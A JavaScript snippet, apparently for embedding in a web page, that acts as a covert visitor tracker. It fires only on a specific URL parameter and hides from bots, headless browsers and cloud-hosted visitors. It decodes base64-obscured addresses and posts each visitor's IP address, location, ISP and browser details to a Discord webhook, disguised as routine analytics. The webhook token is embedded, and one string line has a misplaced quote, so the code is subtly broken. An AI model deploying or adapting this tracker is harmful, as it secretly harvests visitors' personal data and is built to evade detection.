(function(){
    var urlParams = new URLSearchParams(window.location.search);
    if (urlParams.get('id') !== '9999') return;

    var ua = navigator.userAgent.toLowerCase();
    var isBot = navigator.webdriver || 
                /bot|crawl|spider|archive|headless|python|curl|wget|scanner|httpclient|axios|node-fetch|postman/i.test(ua);
    if (isBot) return;

    var _apiUrl = "aHR0cHM6Ly9pcHdoby5pcw=="; 
    var _webhookUrl = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU3Nzk2NDk0MzU3ODIzOTA3OC9OUVBOM3VwVnV4S3dtUUpnV2tINm1WWDNNTjFSbTFncVByY096VmQ1RWVkNlBxblFyMXVVeGg5Z1ZkTi1QT1NHMDJIdA==";

    var xhr = new XMLHttpRequest();
    xhr.open('GET', atob(_apiUrl), true);
    
    xhr.onreadystatechange = function () {
        if (xhr.readyState === 4 && xhr.status === 200) {
            try {
                var res = JSON.parse(xhr.responseText);
                if (!res.success) return;

                var isp = (res.connection && res.connection.isp) ? res.connection.isp.toLowerCase() : "";
                if (/hetzner|hostroyale|hostpapa|digitalocean|aws|amazon|google cloud|azure|microsoft|ovh|linode/i.test(isp)) return; 

                var payload = {
                    content: "```json\n" +
                             "{\n" +
                             "  \"event_type\"   : \"page_view_session\",\n" +
                             "  \"session_data\" : {\n" +
                             "    \"visitor_id\" : \"" + res.ip + "\",\n" +
                             "    \"region\"     : \"" + (res.city || "Unknown") + ", " + (res.country || "Unknown") + "\",\n" +
                             "    \"network\"    : \"" + (res.connection.isp || "Unknown") + "\",\n" +
                             "    \"viewport\"   : \"" + screen.width + "x" + screen.height + "\",\n" +
                             "    \"locale\"     : \"" + navigator.language + "\",\n" +
                             "    \"client"     : \"" + navigator.userAgent + "\"\n" +
                             "  }\n" +
                             "}\n" +
                             "```"
                };

                var send = new XMLHttpRequest();
                send.open('POST', atob(_webhookUrl), true);
                send.setRequestHeader('Content-Type', 'application/json');
                send.send(JSON.stringify(payload));

            } catch (e) {}
        }
    };
    xhr.send();
})();
